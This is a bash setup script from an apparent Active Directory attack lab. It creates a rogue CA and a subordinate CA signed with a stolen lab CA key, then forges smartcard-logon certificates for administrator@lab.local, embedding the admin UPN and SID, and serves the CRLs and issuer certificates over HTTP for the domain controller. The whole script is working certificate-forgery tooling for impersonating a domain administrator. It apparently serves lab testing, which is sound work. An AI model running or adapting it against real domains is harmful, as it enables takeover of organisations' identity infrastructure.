#!/usr/bin/env bash
# h19-setup.sh - Wave 3 block 5, H19.
# Builds two issuers on Kali:
#   rogue/  self-signed CA "ESC-H19-Rogue-CA" (the Root-store and CA-container rows)
#   sub/    subordinate of the lab CA (the NTAuth rows), signed with the lab CA key
#           recovered in the ESC5 block (/home/labuser/esc5c/lab-ca.{crt,key})
# and two leaves for administrator@lab.local:
#   rogue-admin.pfx  forged with cep (certipy-ext) from the rogue CA
#   sub-admin.pfx    signed with openssl from the SubCA, EKU + AIA + CDP
# Everything is served over HTTP on 10.0.0.50:8085 so the DC can fetch the
# CRLs and the issuer certificates.
set -u
W=/home/labuser/h19
export PATH=$HOME/.local/bin:$PATH
mkdir -p "$W/rogue" "$W/sub" "$W/sub/ca/newcerts" "$W/www"
cd "$W" || exit 1

BASE=http://10.0.0.50:8085
SID_ADMIN='S-1-5-21-1111111111-2222222222-3333333333-500'

echo "== 0. inputs"
ls -l /home/labuser/esc5c/lab-ca.crt /home/labuser/esc5c/lab-ca.key 2>&1
LAB_FP=$(openssl x509 -in /home/labuser/esc5c/lab-ca.crt -noout -fingerprint -sha1 | cut -d= -f2)
echo "lab CA sha1 = $LAB_FP"

echo "== 1. rogue self-signed CA with CDP and AIA"
openssl req -x509 -newkey rsa:2048 -nodes -days 3650 \
  -keyout rogue/rogue.key -out rogue/rogue.crt \
  -subj "/CN=ESC-H19-Rogue-CA/O=lab.local" \
  -addext "basicConstraints=critical,CA:TRUE" \
  -addext "keyUsage=critical,keyCertSign,cRLSign" \
  -addext "subjectKeyIdentifier=hash" \
  -addext "crlDistributionPoints=URI:$BASE/rogue/ca.crl" \
  -addext "authorityInfoAccess=caIssuers;URI:$BASE/rogue/ca.crt" 2>&1 | tail -2
openssl pkcs12 -export -out rogue/rogue.pfx -inkey rogue/rogue.key -in rogue/rogue.crt -passout pass:
openssl x509 -in rogue/rogue.crt -outform DER -out rogue/rogue.der
cat > rogue/ca.cnf <<EOF
[ca]
default_ca = CA_default
[CA_default]
dir = $W/rogue
database = \$dir/index.txt
new_certs_dir = \$dir/newcerts
certificate = \$dir/rogue.crt
private_key = \$dir/rogue.key
serial = \$dir/serial
crlnumber = \$dir/crlnumber
default_md = sha256
default_crl_days = 3650
policy = policy_any
unique_subject = no
[policy_any]
commonName = optional
organizationalUnitName = optional
EOF
: > rogue/index.txt; echo 2000 > rogue/serial; echo 2000 > rogue/crlnumber
openssl ca -config rogue/ca.cnf -gencrl -out rogue/ca.crl -batch 2>&1 | tail -1

echo "== 2. subordinate CA of the lab root"
cat > sub/ext.cnf <<EOF
[v3]
basicConstraints=critical,CA:TRUE,pathlen:0
keyUsage=critical,keyCertSign,cRLSign
subjectKeyIdentifier=hash
authorityKeyIdentifier=keyid,issuer
crlDistributionPoints=URI:$BASE/sub/ca.crl
authorityInfoAccess=caIssuers;URI:$BASE/lab-ca.crt
EOF
openssl req -new -newkey rsa:2048 -nodes -keyout sub/sub.key -out sub/sub.csr \
  -subj "/CN=ESC-H19-Sub-CA/O=lab.local" 2>&1 | tail -1
openssl x509 -req -in sub/sub.csr -CA /home/labuser/esc5c/lab-ca.crt -CAkey /home/labuser/esc5c/lab-ca.key \
  -CAcreateserial -days 700 -extfile sub/ext.cnf -extensions v3 -out sub/sub.crt 2>&1 | tail -1
openssl x509 -in sub/sub.crt -noout -issuer -subject -dates
openssl pkcs12 -export -out sub/sub.pfx -inkey sub/sub.key -in sub/sub.crt -passout pass:
openssl x509 -in sub/sub.crt -outform DER -out sub/sub.der
cat > sub/ca.cnf <<EOF
[ca]
default_ca = CA_default
[CA_default]
dir = $W/sub
database = \$dir/index.txt
new_certs_dir = \$dir/newcerts
certificate = \$dir/sub.crt
private_key = \$dir/sub.key
serial = \$dir/serial
crlnumber = \$dir/crlnumber
default_md = sha256
default_crl_days = 700
policy = policy_any
unique_subject = no
[policy_any]
commonName = optional
organizationalUnitName = optional
EOF
: > sub/index.txt; echo 3000 > sub/serial; echo 3000 > sub/crlnumber
openssl ca -config sub/ca.cnf -gencrl -out sub/ca.crl -batch 2>&1 | tail -1

echo "== 3. leaf under the SubCA (openssl, EKU + AIA + CDP)"
openssl req -new -newkey rsa:2048 -nodes -keyout sub/leaf.key -out sub/leaf.csr \
  -subj "/CN=Administrator/DC=lab/DC=local" 2>&1 | tail -1
cat > sub/leaf.ext <<EOF
basicConstraints=CA:FALSE
keyUsage=critical,digitalSignature
extendedKeyUsage=clientAuth,1.3.6.1.4.1.311.20.2.2
subjectAltName=otherName:1.3.6.1.4.1.311.20.2.3;UTF8:administrator@lab.local
subjectKeyIdentifier=hash
authorityKeyIdentifier=keyid,issuer
crlDistributionPoints=URI:$BASE/sub/ca.crl
authorityInfoAccess=caIssuers;URI:$BASE/sub/sub.crt
EOF
openssl x509 -req -in sub/leaf.csr -CA sub/sub.crt -CAkey sub/sub.key -CAcreateserial \
  -days 700 -extfile sub/leaf.ext -out sub/leaf.crt 2>&1 | tail -1
openssl pkcs12 -export -out sub/sub-admin.pfx -inkey sub/leaf.key -in sub/leaf.crt -passout pass:

echo "== 4. leaf under the rogue CA (cep forge, -eku for the missing EKU)"
rm -f rogue/rogue-admin.pfx
/home/labuser/cep/bin/cep forge -ca-pfx rogue/rogue.pfx \
  -upn administrator@lab.local -sid "$SID_ADMIN" \
  -eku 1.3.6.1.5.5.7.3.2 -eku 1.3.6.1.4.1.311.20.2.2 \
  -crl "$BASE/rogue/ca.crl" -out rogue/rogue-admin.pfx 2>&1 | tail -4

echo "== 5. stage and serve"
cp rogue/rogue.crt "$W/www/h19-rogue.crt"
cp rogue/ca.crl    "$W/www/ca.crl"
cp sub/sub.crt     "$W/www/sub.crt"
cp sub/ca.crl      "$W/www/sub-ca.crl"
cp /home/labuser/esc5c/lab-ca.crt "$W/www/lab-ca.crt"
mkdir -p "$W/www/rogue" "$W/www/sub"
cp rogue/rogue.crt rogue/ca.crl "$W/www/rogue/"
cp sub/sub.crt sub/ca.crl "$W/www/sub/"
pkill -f "http.server 8085" 2>/dev/null; sleep 1
nohup python3 -m http.server 8085 --directory "$W/www" >/dev/null 2>&1 &
sleep 2
for f in ca.crl sub-ca.crl sub.crt h19-rogue.crt sub/sub.crt rogue/ca.crl lab-ca.crt; do
  printf '%-16s %s\n' "$f" "$(curl -s -o /dev/null -w '%{http_code}' $BASE/$f)"
done

echo "== 6. fingerprints (DC matching keys)"
for c in rogue/rogue.crt sub/sub.crt; do
  echo "$c sha1=$(openssl x509 -in $c -noout -fingerprint -sha1 | cut -d= -f2) subj=$(openssl x509 -in $c -noout -subject)"
done
echo "leaf ext:"
openssl x509 -in rogue/rogue.crt -noout -text | sed -n '/X509v3 extensions/,/Signature Algorithm/p' | head -20
openssl pkcs12 -in rogue/rogue-admin.pfx -passin pass: -clcerts -nokeys -legacy 2>/dev/null \
  | openssl x509 -noout -text | sed -n '/X509v3 extensions/,/Signature Algorithm/p' | head -24
openssl x509 -in sub/leaf.crt -noout -text | sed -n '/X509v3 extensions/,/Signature Algorithm/p' | head -24
echo "RESULT: H19_SETUP_OK"
